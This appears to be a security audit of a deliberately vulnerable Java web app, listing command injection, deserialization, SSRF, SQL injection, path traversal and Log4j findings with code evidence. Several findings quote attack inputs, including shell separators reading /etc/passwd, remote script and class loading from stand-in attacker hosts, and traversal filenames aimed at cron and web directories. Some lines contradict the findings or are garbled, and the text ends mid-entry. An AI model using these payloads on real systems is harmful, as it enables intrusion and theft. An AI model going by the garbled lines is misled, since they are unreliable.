
## src/main/java/org/joychou/RMI/Server.java

### [LOW] Unauthenticated, unencrypted RMI service exposed on default registry
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```
    Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
    LocateRegistry.createRegistry(1099);
    Registry registry = LocateRegistry.getRegistry();
    registry.bind("Hello", stub);
```
- **Explanation**: the running JVM exports an RMI object and binds it to the default registry on the well-known port 1099 with no SSL/TLS, no client authentication/authorization, and no network scoping. Any RMI client that can reach the registry and the exported port can look up “Hello” and invoke its methods. The current `sayHello()` method only returns a constant string, so direct impact is limited, but the endpoint is exposed without protection and can be made unsuitable for any sensitive remote functionality.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] Unauthenticated OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` query parameter is appended unsanitized to a `sh -c` command. No authentication/authorization checks are present on `/codeinject`, so any remote client can execute arbitrary shell commands with the privileges of the application. The endpoint's own javadoc confirms the exploit: `?filepath=/tmp;cat /etc/passwd` produces `sh -c "ls -la /tmp;cat /etc/passwd"`. An attacker can read arbitrary files, write/delete data, or establish persistence, and the output is returned directly in the response.

### [CRITICAL] Unauthenticated OS command injection via unvalidated `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `host` request header is attacker-controlled and is concatenated directly into a `curl` command executed via `sh -c`. A client can send `Host: evil.com; <arbitrary command>` (or embed command substitution/pipes), yielding arbitrary OS command execution plus SSRF-style outbound requests through the server. No origin/header validation or authentication exists, and the command output is returned to the caller.

### [MEDIUM] Shell command built by string concatenation behind a opaque filter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: Although a `SecurityUtil.cmdFilter` is applied before execution, the command is still constructed with untrusted-influenced input through shell string concatenation. The filter's implementation is not visible in this file, so its completeness cannot be verified — any parsing or coverage gap in the filter (e.g., alternative command separators, encoding tricks, whitespace/quoting bypasses) results in arbitrary command execution, same as the other two endpoints. Correct usage of the Shell should be avoided entirely (no `sh -c`; pass arguments as an array to `ProcessBuilder`), and input validation should be done at the boundary rather than via shell filtering.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin header with credentials (permissive CORS)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```
    @GetMapping("/vuln/origin")
    public String vuls1(HttpServletRequest request, HttpServletResponse response) {
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
        return info;
    }
```
- **Explanation**: The endpoint copies the attacker-controlled `Origin` request header verbatim into `Access-Control-Allow-Origin` and additionally sets `Access-Control-Allow-Credentials: true`. Any website (attacker-controlled `https://evil.com`) that the victim's browser visits can issue cross-origin, cookie-authenticated `fetch`/XHR requests to this endpoint; the response includes the authenticated subject's data (in this file the payload is a static string, but the same pattern protects any endpoint returning authenticated data), and the browser is told to trust the response. This is the standard "reflect origin + credentials" CORS bypass, which allows an untrusted origin to read credentialed responses. An attacker should never emit a request-controlled origin alongside `Access-Control-Allow-Credentials: true`; the server must validate the origin against a fixed allowlist and reflect only that (e.g., only whitelisted origins, never `*` with credentials), or omit credentials entirely.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unauthenticated Java deserialization from attacker-controlled cookie

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The `/deserialize/rememberMe/vuln` endpoint accepts an unsigned `REMEMBER_ME_COOKIE` cookie, Base64-decodes it, and passes the bytes straight into `ObjectInputStream.readObject()`. Because no authentication, signature check, or type filtering is applied, an attacker can submit a malicious serialized payload (e.g., a Commons-Collections / ysoserial gadget chain, as the method's own Javadoc documents) and achieve arbitrary code execution in the server process. This takes full advantage of the endpoint being unauthenticated and reachable over HTTP.

### [HIGH] Jackson deserialization with `enableDefaultTyping()` on untrusted payload

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:90-93`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
    mapper.writeValueAsString(obj);
```
- **Explanation**: The `/jackson` endpoint binds an unauthenticated HTTP parameter (`payload`) and deserializes it with `mapper.enableDefaultTyping()` and a target type of `Object.class`. Default typing lets the mapper instantiate arbitrary classes from the `@class`/type information embedded in the JSON, which is the documented root cause of Jackson-based RCE gadget chains (the commented-out `org.jsecurity.realm.jndi.JndiRealmFactory` payload in line 87 shows the intended attack). An attacker can reach this endpoint over the network to execute arbitrary code or trigger out-of-band interactions, and the response is discarded (`writeValueAsString` result is unused) without any validation or error handling beyond a print stack trace.

### [LOW] Blacklist-based class filtering for deserialization (incomplete protection)

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-78`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
in.close();
```
- **Explanation**: The "secure" variant relies on a blacklist-style input stream that only throws when the deserialized class is explicitly on a known-bad list (and otherwise lets deserialization proceed). Blacklists are inherently incomplete: any gadget chain using a class not on the list (e.g., other libraries' gadget makers) bypasses the check and yields the same arbitrary-code-execution impact as the "vuln" endpoint. Fail-closed whitelisting (or the `enableUnsafeSerialization`-style allow-list) is required for this check to be meaningful.

_No other vulnerabilities found._

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure deserialization of untrusted user input via Fastjson `JSON.parseObject`
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping(value = "/deserialize", method = {RequestMethod.POST})
@ResponseBody
public String Deserialize(@RequestBody String params) {
    // 如果Content-Type不设置application/json格式，post数据会被url编码
    try {
        // 将post提交的string转换为json
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
    } catch (Exception e) {
        return e.toString();
    }
}
```
and, as a demonstration of the exploitability, the payload in `main()` (line 32-33):
```java
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [...], \"_name\": \"lightless\", ...}";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The `/fastjson/deserialize` endpoint passes the raw, attacker-controlled request body straight into `JSON.parseObject(params)` with no whitelist/safe-mode restriction (and no `Feature.DisableDefaultTyping`/`SafeMode`). Fastjson auto-instantiates classes referenced by the `@type`/`type` fields, so a crafted JSON payload can instantiate dangerous gadget chains (e.g., the Xalan `TemplatesImpl` payload embedded in this same file, which has been used to achieve arbitrary code execution). Since this is an unauthenticated POST endpoint, any remote attacker can submit the payload and execute arbitrary code on the server with the application's privileges. This is a critical, unauthenticated deserialization RCE. The same unsafe call is present in `main()` (line 33), with `Feature.SupportNonPublicField` explicitly enabling non-public field access, further weakening any protection.

_Note: the file also embeds a ready-made exploit payload and an `main()` that fires it — the payload itself is not a secret, but it confirms the deserialization path is exploitable; the vulnerable endpoint remains the exposed attack surface._

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Arbitrary file write / path traversal via attacker-controlled upload filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22 / CWE-434
- **Evidence**:
```java
// uplaod any file
...
// Get the file and save it somewhere
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is taken verbatim from the client multipart request and concatenated directly into the destination path. No normalization, sanitization, or extension allow-list is applied (this endpoint explicitly accepts any file). A client can send a filename such as `../../etc/cron.d/evil.sh` (or `../../webapps/ROOT/static/evil.jsp`) and the server will write attacker-controlled bytes to that resolved location, escaping `/tmp/` entirely. Since no content validation exists, this is an arbitrary file write with arbitrary content, which can lead to web shell deployment, overwriting application/config files, or cron/startup files depending on process privileges.

### [HIGH] Path traversal in picture upload despite suffix/MIME/image checks
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
...
String filePath = UPLOADED_FOLDER + fileName;
...
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The suffix whitelist check only validates the substring after the last `.` in the filename. It does not validate the directory portion of the filename. A filename like `../../etc/cron.d/payload.jpg` (or `../../../webapps/ROOT/static/pwn.png`) yields a valid `.jpg` suffix, can be paired with a `Content-Type: image/jpeg` header (not on the blacklist), and the attacker's content must merely decode as an image via `ImageIO.read` — which the attacker can satisfy by uploading a real image. The subsequent `Paths.get(UPLOADED_FOLDER + fileName)` resolves the `..` segments, so the image file is written outside `/tmp/` to an attacker-chosen path (e.g., `/etc/...` or a web-servable directory). The `convert()` helper also writes to `UPLOADED_FOLDER + uuid + suffix` where `suffix` is `fileName.substring(fileName.lastIndexOf("."))` — with a filename such as `a/.b/evil/../../etc/x.jpg`, the suffix segment itself can contain `/` and `..`, writing outside the folder before validation even runs (validation at line 97 occurs after `convert()` at line 93).

### [MEDIUM] Shared mutable static `randomFilePath` across concurrent requests
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
boolean isImageFlag = isImage(excelFile);
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is `static`, so concurrent `/file/upload/picture` requests overwrite each other's shared temp-path value. Request A's `deleteFile(randomFilePath)` can delete request B's in-progress temporary file (and vice versa), causing unintended deletion of files and nondeterministic behavior. Because the temp file is created from attacker-influenced filenames/suffixes, a racing request can also delete a file it does not own in the shared `/tmp/` directory.

### [LOW] Unvalidated filename substring can throw / NPE
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-248
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf(".")); // 获取文件后缀名
```
- **Explanation**: If the uploaded filename contains no `.`, `lastIndexOf(".")` returns `-1` and `substring(-1)` throws `IllegalArgumentException` (unhandled → HTTP 500), and `convert()` likewise parses the suffix before validation. While a minor robustness issue, it is attacker-triggerable and trivially bypasses the normal error handling path.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Authentication cookie set without HttpOnly / SameSite attributes
- **File**: `src/main/java/org/joychou/controller/Jwt.java:44`
- **CWE**: CWE-1004 (Sensitive Cookie in HTTPS Session Without 'HttpOnly' Flag), CWE-352 (CSRF)
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token (`USER_COOKIE`) is a session credential, but the cookie is only marked `Secure` — it is not marked `HttpOnly` and has no `SameSite` attribute. Because it omits `HttpOnly`, any script executing in the origin (e.g., via any stored/reflected XSS or third-party script on the page) can read the cookie value with `document.cookie` and exfiltrate the JWT for account takeover. The missing `SameSite` attribute leaves the cookie exposed to cross-site request forgery (the endpoints are `@GetMapping`, i.e., safe methods that browsers will fire cross-site, and the cookie will be attached by the browser). The fix is `cookie.setHttpOnly(true)` and setting `SameSite=Lax`/`Strict` (e.g., via `Set-Cookie` header with `SameSite=Strict; HttpOnly; Secure; Path=/`).

### [LOW] Log injection via unsanitized user name in log statement
- **File**: `src/main/java/org/joychou/controller/Jwt.java:34`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs)
- **Evidence**:
```
log.info("Current login user is " + loginUser);
```
- **Explanation**: `loginUser` comes directly from the authenticated principal and is concatenated into the log message without escaping. A username containing CR/LF or log-delimiter characters can forge additional log lines, mislead audits, and obscure the real trail (and can be used to inject fake log entries or amplify log injection across linked systems).

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Remote code execution via untrusted input passed to vulnerable Log4j vulnerable sink (Log4Shell-class JNDI injection)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The unauthenticated `/log4j` endpoint takes a `token` request parameter and passes it directly to a Log4j logger at line 20. In Log4j versions with the vulnerable message lookup behavior, a lookup-style payload embedded in the message (e.g., a `${...}` reference) is processed during logging, triggering server-side JNDI resolution. An attacker who controls the `token` value can force the server to resolve an attacker-controlled JNDI target, which can lead to arbitrary remote code execution or internal network requests (outbound connection to an attacker-controlled resolver) and disclosure of internal resources. The same pattern exists in the static `main` method (line 26) if executed. The companion bug condition is a vulnerable Log4j version on the classpath (no mitigation is present in code), so the real fix is upgrading/patching Log4j and never logging raw untrusted input as a message string.

### [MEDIUM] Unauthenticated endpoint that reflects unsanitized request input
- **File**: `src/main/java/org/joychou/controller/Log4j.java:19`
- **CWE**: CWE-200 / CWE-20
- **Evidence**:
```
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The endpoint is exposed with no authentication/authorization and returns the attacker-supplied `token` verbatim in the response. Any caller can cause arbitrary strings to be echoed by the server. On its own it is limited (typically plain-text response body), but combined with the logging sink above it lets unauthenticated users drive server-side lookups and reflection. It should be removed entirely; if a logging endpoint is truly required, the input must be treated as untrusted (never interpolated into log messages) and access control/validation added.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unsanitized arbitrary file read via path traversal (`/path_traversal/vul`)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
and in `getImgBase64` (lines 43–46):
```
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The endpoint takes `filepath` directly from the query string and reads it with `new File(imgFile)` / `Files.readAllBytes(Paths.get(imgFile))` with no normalization, whitelist, or base-directory confinement. Any unauthenticated caller can request `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (or an absolute path) and receive the file contents Base64-encoded in the response body. This yields arbitrary local file disclosure (credentials, `/etc/passwd`, application config, keys), with no size limit — a large file is also loaded fully into memory. Any filesystem file readable by the process is exposed.

### [LOW] Secure endpoint ignores the return value of `SecurityUtil.pathFilter`
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:31-35`
- **CWE**: CWE-22
- **Evidence**:
```
if (SecurityUtil.pathFilter(filepath) == null) {
    logger.info("Illegal file path: " + filepath);
    return "Bad boy. Illegal file path.";
}
return getImgBase64(filepath);
```
- **Explanation**: The validation result (and any sanitized path it returns) is discarded; the original `filepath` is passed to `getImgBase64`. If the filter returns a normalized/confined path or only validates some input forms, the guarded endpoint still reads the raw, unfiltered path — i.e., validation does not actually safeguard the read. Exploitability depends on the filter's exact contract, but the code structurally fails to use the validated path, so the "secure" endpoint should not be treated as a reliable defense. (The fully unguarded `/path_traversal/vul` endpoint is the clearly exploitable instance.)

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unauthenticated arbitrary expression evaluation / remote code execution endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:21`
- **CWE**: CWE-94
- **Evidence**:
```
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: `/vuln1` reads the raw request body and passes it straight into `ExpressRunner.execute(...)` with no input validation, allow-listing, or security-risk restrictions. The class's own comment shows this expression engine can construct and instantiate remote classes — e.g. `url = 'http://sb.dog:8888/'; classLoader = new java.net.URLClassLoader([new java.net.URL(url)]); classLoader.loadClass('Hello').newInstance();`. An unauthenticated attacker can therefore supply arbitrary Java-expression payloads that load/instantiate classes from attacker-controlled URLs, instantiate arbitrary objects, and invoke methods to achieve remote code execution and class-based gadget chains. There is no ACL on the endpoint (it is a public `@RestController` mapping, and note the bean `value = "/qlexpress"` only names the bean, it is not a base path). The separate `/sec` endpoint shows the intended safe pattern (forbid risky methods + allow only `String.length`), but `/vuln1` completely bypasses it, and the global `QLExpressRunStrategy` flag set by `/sec` does not make `/vuln1` safe or reliably restricted (it depends on call ordering / global mutable static state).

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS command execution via `Runtime.exec` with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78 (Improper Neutralization of Special Elements used in an OS Command)
- **Evidence**:
```
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        ...
        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` query parameter is passed directly to `Runtime.exec(String)`. Any unauthenticated caller can execute arbitrary OS commands by requesting `/rce/runtime/exec?cmd=<payload>` (and read stdout via the response body). This grants full arbitrary command execution in the application's context.

### [CRITICAL] OS command execution via `/bin/sh -c` with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {
        ...
        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The `cmd` query parameter is placed as the argument to `/bin/sh -c`, so an attacker can supply any shell command (e.g. `cmd=id; cat /etc/passwd`) and have its output returned in the response. Unauthenticated remote command execution.

### [CRITICAL] Arbitrary remote JavaScript execution / script injection via Rhino/Nashorn `load()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-95 (Improper Neutralization of Directives in Dynamically Evaluated Code)
- **Evidence**:
```
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The attacker-controlled `jsurl` is interpolated into a `load("...")` script that is evaluated by the JS engine (which can invoke Java). The attacker can supply a URL to attacker-controlled JS (e.g. `http://attacker.example/zz.js`) that executes arbitrary Java/JS (e.g. `java.lang.Runtime.getRuntime().exec(...)`), and the `%s`/quote interpolation can also be broken out of the string. This yields unauthenticated remote code execution plus SSRF (the server fetches the attacker-supplied URL).

### [CRITICAL] Unsafe deserialization (arbitrary class instantiation) via default SnakeYAML `Yaml`
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` uses the default (unsafe) constructor, which permits instantiation of arbitrary Java classes from attacker-supplied YAML. An unauthenticated caller can pass a malicious `content` payload (e.g. the `!!javax.script.ScriptEngineManager` class-loading chain against a remote jar) and trigger arbitrary class instantiation / code execution. Note the sibling `/sec/yarm` endpoint correctly uses `SafeConstructor` (lines 117-120) and is not affected.

### [CRITICAL] Arbitrary script execution via `GroovyShell.evaluate`
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-95
- **Evidence**:
```
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` parameter is evaluated directly as Groovy code. Any unauthenticated caller can run arbitrary Groovy/Java statements (e.g. `content="open -a Calculator".execute()` or full `Runtime.getRuntime().exec(...)`), granting remote code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation in JDBC `Statement` — credentials returned to caller
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string and executed. An unauthenticated attacker can inject e.g. `' OR '1'='1` to dump the entire `users` table, and the endpoint passwords it and returns results (`rs.getString("password")`) directly in the HTTP response.

### [CRITICAL] SQL injection via misuse of `PreparedStatement` (placeholder never used)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The SQL is built by concatenation before being handed to `prepareStatement()`, which never binds a parameter. The `?`-based protection is completely bypassed; the same class of injection as the `jdbc/vuln` endpoint applies (e.g. `joychou' or '1'='1`), and returned rows include passwords.

### [CRITICAL] SQL injection in MyBatis `findByUserNameVuln01` (documented injection endpoint)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:182`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: User input is passed straight through to a mapper method whose purpose, per the Javadoc and documented payload (`username=joychou' or '1'='1` → `select * from users where username = 'joychou' or '1'='1'`), is to interpolated the value into SQL (e.g. `${...}` instead of `#{...}`). The mapper implementation is not shown, but the endpoint is explicitly documented as an injection sink and returns user rows; the attacker can inject and extract users. The MyBatis mappers are not part of this file, so exact injection semantics should be verified against the mapper XML.

### [CRITICAL] SQL injection in MyBatis `findByUserNameVuln02` (LIKE-clause injection)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:192`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Per the documented payload (`joychou' or '1'='1` → `select * from users where username like '%joychou' or '1'='1%'`), the input is interpolated into a LIKE pattern outside parameter binding. Injection yields all rows. Again the mapper XML is not shown, so the exact interpolation format should be confirmed before final sign-off.

### [HIGH] SQL injection / ORDER BY injection in MyBatis `findByUserNameVuln03`
- **File**: `src/main/java/org/joychou/controller/SQLI.java:202`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` request parameter is passed unsanitized to a mapper that builds `ORDER BY <sort>` (documented payload: `sort=id desc--` → `select * from users order by id desc-- asc`). This allows arbitrary `ORDER BY` / clause injection and results are returned to the caller. Mapper semantics are not shown; the injection depends on the mapper interpolating `sort` into the SQL (not using a bind parameter for the ORDER BY column).

Note: the `sec04` variant at line 240-243 uses `SecurityUtil.sqlFilter(sort)` before passing the value onward. It is the intended "secured" pattern, so it is not flagged as a confirmed vulnerability, though SQL identifier filtering is brittle and should be verified — not reported here as an active defect.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated SSRF / arbitrary local file read via `/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        InputStream inputStream = null;
        OutputStream outputStream = null;
        try {
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
            outputStream = response.getOutputStream();
            while ((length = inputStream.read(bytes)) > 0) {
                outputStream.write(bytes, 0, length);
            }
        } catch (Exception e) {
            logger.error(e.toString());
        } finally {
```
- **Explanation**: The endpoint takes an attacker-controlled `url` with no protocol validation, no `SecurityUtil` SSRF hook, and no authentication, then streams whatever `u.openStream()` returns directly into the HTTP response. Because `openStream()` honors `file:`, `ftp:`, `jar:`, etc., a request such as `/ssrf/openStream?url=file:///etc/passwd` returns local file contents to the caller; `http://` URLs to internal services/metadata endpoints are proxied back as well. This is a full unauthenticated SSRF with reflected content.

### [CRITICAL] Unauthenticated SSRF with arbitrary URL protocols via `/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The method hands the attacker-supplied `url` straight to `HttpUtils.URLConnection()` with no checks or hooks (contrast with the `/sec` variant). Per the class comment, this path supports `file ftp mailto http https jar netdoc`, so callers can read local files (`file:///etc/passwd`), hit internal services, or fetch cloud metadata — with the response returned to the attacker. Fully unauthenticated.

### [HIGH] Unauthenticated SSRF via `/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: No protocol check, no `SecurityUtil.startSSRFHook()`/`stopSSRFHook()`, no authentication; the caller's URL is fetched server-side and returned. This is a direct, unauthenticated SSRF (including internal `http://` hosts and redirects).

### [HIGH] Unauthenticated SSRF via `/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: No protection or validation; the supplied URL is fetched by the async client and returned. Unauthenticated SSRF to internal services / cloud endpoints.

### [HIGH] Unauthenticated SSRF via `/restTemplate/vuln1` and `/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }


    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: Both endpoints pass a raw, attacker-controlled URL to the service layer with no protocol validation, no hook, and no authentication. An attacker can use these to reach internal services and the response is returned to the caller — unauthenticated SSRF (`/restTemplate/vuln2` even follows redirects).

### [HIGH] Unauthenticated SSRF via `/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: No check or hook; Hutool's `HttpUtil.get(url)` fetches the attacker-supplied URL server-side and returns the body. Unauthenticated SSRF including internal host/metadata access.

### [HIGH] DNS-rebinding SSRF bypass plus global JVM DNS-cache mutation via `/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The allow-list is checked once (`checkSSRFWithoutRedirect`) and then the URL is fetched afterward. A hostname under attacker control can resolve to a public/allow-listed address at check time and to an internal/metadata address before the real request, defeating the filter (classic time-of-check/time-of-use DNS rebinding). In addition, any unauthenticated caller mutates JVM-wide security state with `java.security.Security.setProperty("networkaddress.cache.negative.ttl", "0")`, affecting DNS resolution/caching for the entire application process and persisting after the endpoint returns.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Unsafe Velocity template evaluation (SSTI/code injection)
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94
